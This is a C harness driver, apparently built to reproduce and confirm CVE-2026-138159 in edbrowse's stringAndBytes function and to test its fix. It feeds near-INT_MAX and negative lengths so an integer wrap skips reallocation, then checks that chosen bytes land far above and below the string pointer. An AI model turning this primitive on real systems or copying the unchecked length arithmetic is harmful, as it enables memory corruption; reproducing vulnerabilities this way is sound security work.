/* Harness-only driver for CVE-2026-138159 (edbrowse 3.8.19 stringAndBytes).
 * The sink itself is a byte-exact slice of the pinned vendor file or of the
 * upstream fix patch, generated into slices/sink.inc by run.sh. This driver
 * supplies only the allocator helper, the error exit used by the fixed slice,
 * the input bytes and the readback checks. No network is used.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <limits.h>
#include <sys/mman.h>

static char *reallocString(void *p, size_t n)
{
	return (char *)realloc(p, n);
}

#define MSG_ErrorRealloc 7
static void i_printfExit(int msg, size_t n)
{
	fprintf(stderr, "FIXED_REJECT msg=%d n=%zu\n", msg, n);
	exit(3);
}

#include "slices/sink.inc"

static unsigned char chosen(int i)
{
	return (unsigned char)((i * 7 + 3) & 0xff);
}

static void fill(unsigned char *t, int n)
{
	int i;
	for (i = 0; i < n; ++i)
		t[i] = chosen(i);
}

static int verify(const unsigned char *at, int n)
{
	int i;
	for (i = 0; i < n; ++i)
		if (at[i] != chosen(i))
			return 0;
	return 1;
}

int main(int argc, char **argv)
{
	const char *mode = argc > 1 ? argv[1] : "wrap-plain";
	char *p, *region, *base;
	int len, rc = 0;
	unsigned char t[2048];

	if (!strcmp(mode, "wrap-plain")) {
		/* Exact advisory primitive: oldlen + cnt wraps past INT_MAX, so
		 * *l becomes negative and the x > oldlen growth test skips the
		 * realloc; the chosen bytes land at offset ~2 GiB in a lazily
		 * mapped region. No 2 GiB wire transfer or 2 GiB RSS is needed.
		 */
		/* Both stores wrap: the memcpy lands ~2 GiB above p and the
		 * terminator ~2 GiB below it, so cover both in one lazy map. */
		size_t mapsz = (size_t)INT_MAX * 2 + 131072;
		region = (char *)mmap(NULL, mapsz, PROT_READ | PROT_WRITE,
		    MAP_PRIVATE | MAP_ANONYMOUS | MAP_NORESERVE, -1, 0);
		if (region == MAP_FAILED)
			return 2;
		p = base = region + (size_t)INT_MAX + 4096;
		len = INT_MAX - 16;
		fill(t, 64);
		{
			long off = (long)INT_MAX - 16;
			printf("WRAP_PRE len=%d off=%ld\n", len, off);
			stringAndBytes(&p, &len, (char *)t, 64);
			if (len >= 0 || p != base)
				rc = 4;
			if (!verify((unsigned char *)p + off, 64))
				rc = 5;
			printf("WRAP_OK len_after=%d p_same=%d first=0x%02x last=0x%02x off=%ld\n",
			    len, p == base,
			    (unsigned char)p[off], (unsigned char)p[off + 63], off);
		}
		return rc;
	}

	if (!strcmp(mode, "under-plain")) {
		/* State produced by the wrap above, then a smaller append:
		 * oldlen is negative and cnt makes the new length positive
		 * again without realloc, so the memcpy stores chosen bytes
		 * below the string pointer as well as above it.
		 */
		region = (char *)mmap(NULL, 65536, PROT_READ | PROT_WRITE,
		    MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
		if (region == MAP_FAILED)
			return 2;
		p = region + 4096;
		len = -1024;
		fill(t, 2048);
		stringAndBytes(&p, &len, (char *)t, 2048);
		if (len != 1024 || p != region + 4096)
			rc = 6;
		if (!verify((unsigned char *)p - 1024, 2048))
			rc = 7;
		printf("UNDER_OK len_after=%d p_same=%d before=0x%02x after=0x%02x\n",
		    len, p == region + 4096,
		    (unsigned char)p[-1024], (unsigned char)p[1023]);
		return rc;
	}

	if (!strcmp(mode, "under-asan")) {
		p = (char *)malloc(16);
		if (!p)
			return 2;
		len = -1024;
		fill(t, 2048);
		printf("ASAN_UNDER_PRE len=%d cnt=2048\n", len);
		stringAndBytes(&p, &len, (char *)t, 2048);
		printf("ASAN_UNDER_UNEXPECTED_OK\n");
		return 8;
	}

	if (!strcmp(mode, "fixed-origin")) {
		p = (char *)malloc(64);
		if (!p)
			return 2;
		len = INT_MAX - 16;
		fill(t, 64);
		printf("FIXED_ORIGIN_PRE len=%d cnt=64\n", len);
		stringAndBytes(&p, &len, (char *)t, 64);
		printf("FIXED_ORIGIN_UNEXPECTED_OK\n");
		return 9;
	}

	fprintf(stderr, "unknown mode %s\n", mode);
	return 1;
}
